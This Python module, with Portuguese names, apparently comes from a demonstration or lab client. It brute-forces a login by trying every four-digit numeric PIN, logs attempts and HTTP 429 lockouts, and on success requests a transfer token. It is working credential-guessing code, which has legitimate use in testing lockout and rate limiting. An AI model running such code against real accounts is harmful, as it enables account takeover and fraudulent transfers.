
from itertools import islice

import requests

from cliente.configuracao import LIMITE_TENTATIVAS
from cliente.comunicacao import ClienteHTTP


def gerar_senhas_numericas():
    for numero in range(LIMITE_TENTATIVAS):
        yield f"{numero:04d}"


def executar_forca_bruta(
    usuario,
    senhas,
    ao_concluir=None,
    ao_tentar=None,
    cancelamento=None,
    ao_cancelar=None,
):
    cliente = ClienteHTTP()
    resultados = []

    try:
        lista_senhas = list(islice(senhas, LIMITE_TENTATIVAS))

        for indice, senha in enumerate(lista_senhas):
            if cancelamento is not None and cancelamento.is_set():
                if ao_cancelar is not None:
                    ao_cancelar()
                break

            resultado = cliente.autenticar(usuario, senha)

            tentativa = {
                "numero": indice + 1,
                "senha_testada": senha,
                "sucesso": resultado["sucesso"],
                "status_code": resultado["status_code"],
                "tempo_resposta": resultado["tempo_resposta"],
                "erro": resultado["erro"],
                "bloqueada": resultado["status_code"] == 429,
            }

            resultados.append(tentativa)

            if ao_tentar is not None:
                ao_tentar(tentativa.copy())

            if ao_concluir is not None:
                ao_concluir(indice + 1, len(lista_senhas))

            if resultado["sucesso"]:
                try:
                    tentativa["token_transferencia"] = (
                        cliente.solicitar_token_transferencia()
                    )
                    tentativa["erro_transferencia"] = None
                except (requests.RequestException, ValueError) as erro:
                    tentativa["token_transferencia"] = None
                    tentativa["erro_transferencia"] = str(erro)
                break

            if indice < len(lista_senhas) - 1:
                if cancelamento is not None and cancelamento.is_set():
                    if ao_cancelar is not None:
                        ao_cancelar()
                    break
                cliente.aguardar_intervalo()

    finally:
        cliente.encerrar()

    return resultados
